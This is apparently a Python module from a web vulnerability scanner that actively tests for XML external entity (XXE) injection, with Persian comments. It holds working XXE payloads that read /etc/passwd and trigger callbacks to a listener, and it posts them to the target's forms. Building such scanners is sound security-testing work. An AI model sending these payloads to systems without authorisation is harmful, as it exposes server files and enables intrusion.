"""
آنالایزر XXE (فاز vuln_testing — تست فعال) — CWE-611.

برای فرم‌های POST و URLهای دارای پارامتر، یک بدنه‌ی XML با موجودیت بیرونی ارسال می‌شود
(Content-Type: application/xml). اگر محتوای /etc/passwd یا نشانگر listener در پاسخ بود →
قطعی. هیچ فایلی جز فایل عمومی /etc/passwd خوانده می‌شود و چیزی تغییر نمی‌کند.
"""

from __future__ import annotations

import logging

from analyzers.base import (
    BaseAnalyzer,
    Confidence,
    EvidenceResult,
    FindingResult,
    ScanContext,
    ScanPhase,
    Severity,
)
from analyzers.ssrf import PASSWD_MARKERS, CallbackListener, MARKER
from core.finding_factory import make_finding
from core.probe_utils import active_allowed, body_of, post_forms, profile_name

logger = logging.getLogger("shadowscan.analyzers.xxe")

XML_FILE = "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>"
XML_HTTP = "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"{url}\">]><foo>&xxe;</foo>"
CONTENT_TYPES = ("application/xml", "text/xml")
MAX_URLS = 4


def xml_payload(url: str) -> str:
    return XML_HTTP.replace("{url}", url)


class XxeAnalyzer(BaseAnalyzer):
    name = "xxe"
    description = "تشخیص XXE با موجودیت بیرونی file:// و callback محلی (CWE-611)"
    phase = ScanPhase.VULN_TESTING
    category = "xxe"

    async def should_run(self, context: ScanContext) -> bool:
        return bool(self.enabled and (post_forms(context) or context.discovered_params))

    async def analyze(
        self,
        target_url: str,
        context: ScanContext,
        session,
    ) -> list[FindingResult]:
        if not active_allowed(session):
            logger.info("xxe: پروفایل «%s» اجازه تست فعال ندارد؛ بررسی انجام نشد.", profile_name(session))
            return []

        urls: list[str] = []
        for form in post_forms(context):
            if form["url"] not in urls:
                urls.append(form["url"])
        for url in context.discovered_params:
            if url not in urls:
                urls.append(url)
        urls = urls[:MAX_URLS]

        listener = CallbackListener()
        try:
            await listener.start()
        except Exception as exc:
            logger.warning("xxe: listener باز نشد: %s", exc)
            return []

        findings: list[FindingResult] = []
        try:
            for url in urls:
                payloads = (XML_FILE, xml_payload(listener.url), xml_payload(listener.local_url))
                for payload in payloads:
                    try:
                        response = await session.request("POST", url, content=payload, headers={"Content-Type": CONTENT_TYPES[0]})
                    except Exception:
                        continue
                    body = body_of(response)

                    if any(marker in body for marker in PASSWD_MARKERS):
                        findings.append(self._finding(target_url, url, XML_FILE, Confidence.CERTAIN, "پاسخ XML شامل محتوای /etc/passwd بود؛ پارسر XML موجودیت بیرونی را resolve می‌کند."))
                        break

                    if MARKER in body and listener.token in body:
                        findings.append(self._finding(target_url, url, payload, Confidence.CERTAIN, "سرور موجودیت بیرونی HTTP را fetch کرد و پاسخ listener را برگرداند."))
                        break

                if listener.hits and not any(f.location == url for f in findings):
                    findings.append(self._finding(target_url, url, xml_payload(listener.url), Confidence.TENTATIVE, f"listener اسکنر {len(listener.hits)} درخواست از سمت هدف دریافت کرد (blind XXE).", hits=list(listener.hits)))
        finally:
            await listener.stop()

        return findings

    def _finding(self, target_url, url, payload, confidence, observation, hits=None) -> FindingResult:
        return make_finding(
            title="XML External Entity (XXE)" + ("" if confidence == Confidence.CERTAIN else " — احتمال blind"),
            category="xxe",
            location=url,
            target=target_url,
            description=f"بدنه‌ی XML با موجودیت بیرونی به «{url}» ارسال شد و {observation}",
            cwe_id="CWE-611",
            severity=Severity.HIGH,
            confidence=confidence,
            http_method="POST",
            evidence_summary=observation[:200],
            poc_payload=payload[:160],
            evidence=[
                EvidenceResult(ev_type="request", title="درخواست تست", request_data=f"POST {url}\nContent-Type: application/xml\n\n{payload}", payload=payload[:400]),
                EvidenceResult(ev_type="response", title="مشاهده", response_data=observation, extra_data={"hits": hits or []}),
            ],
        )
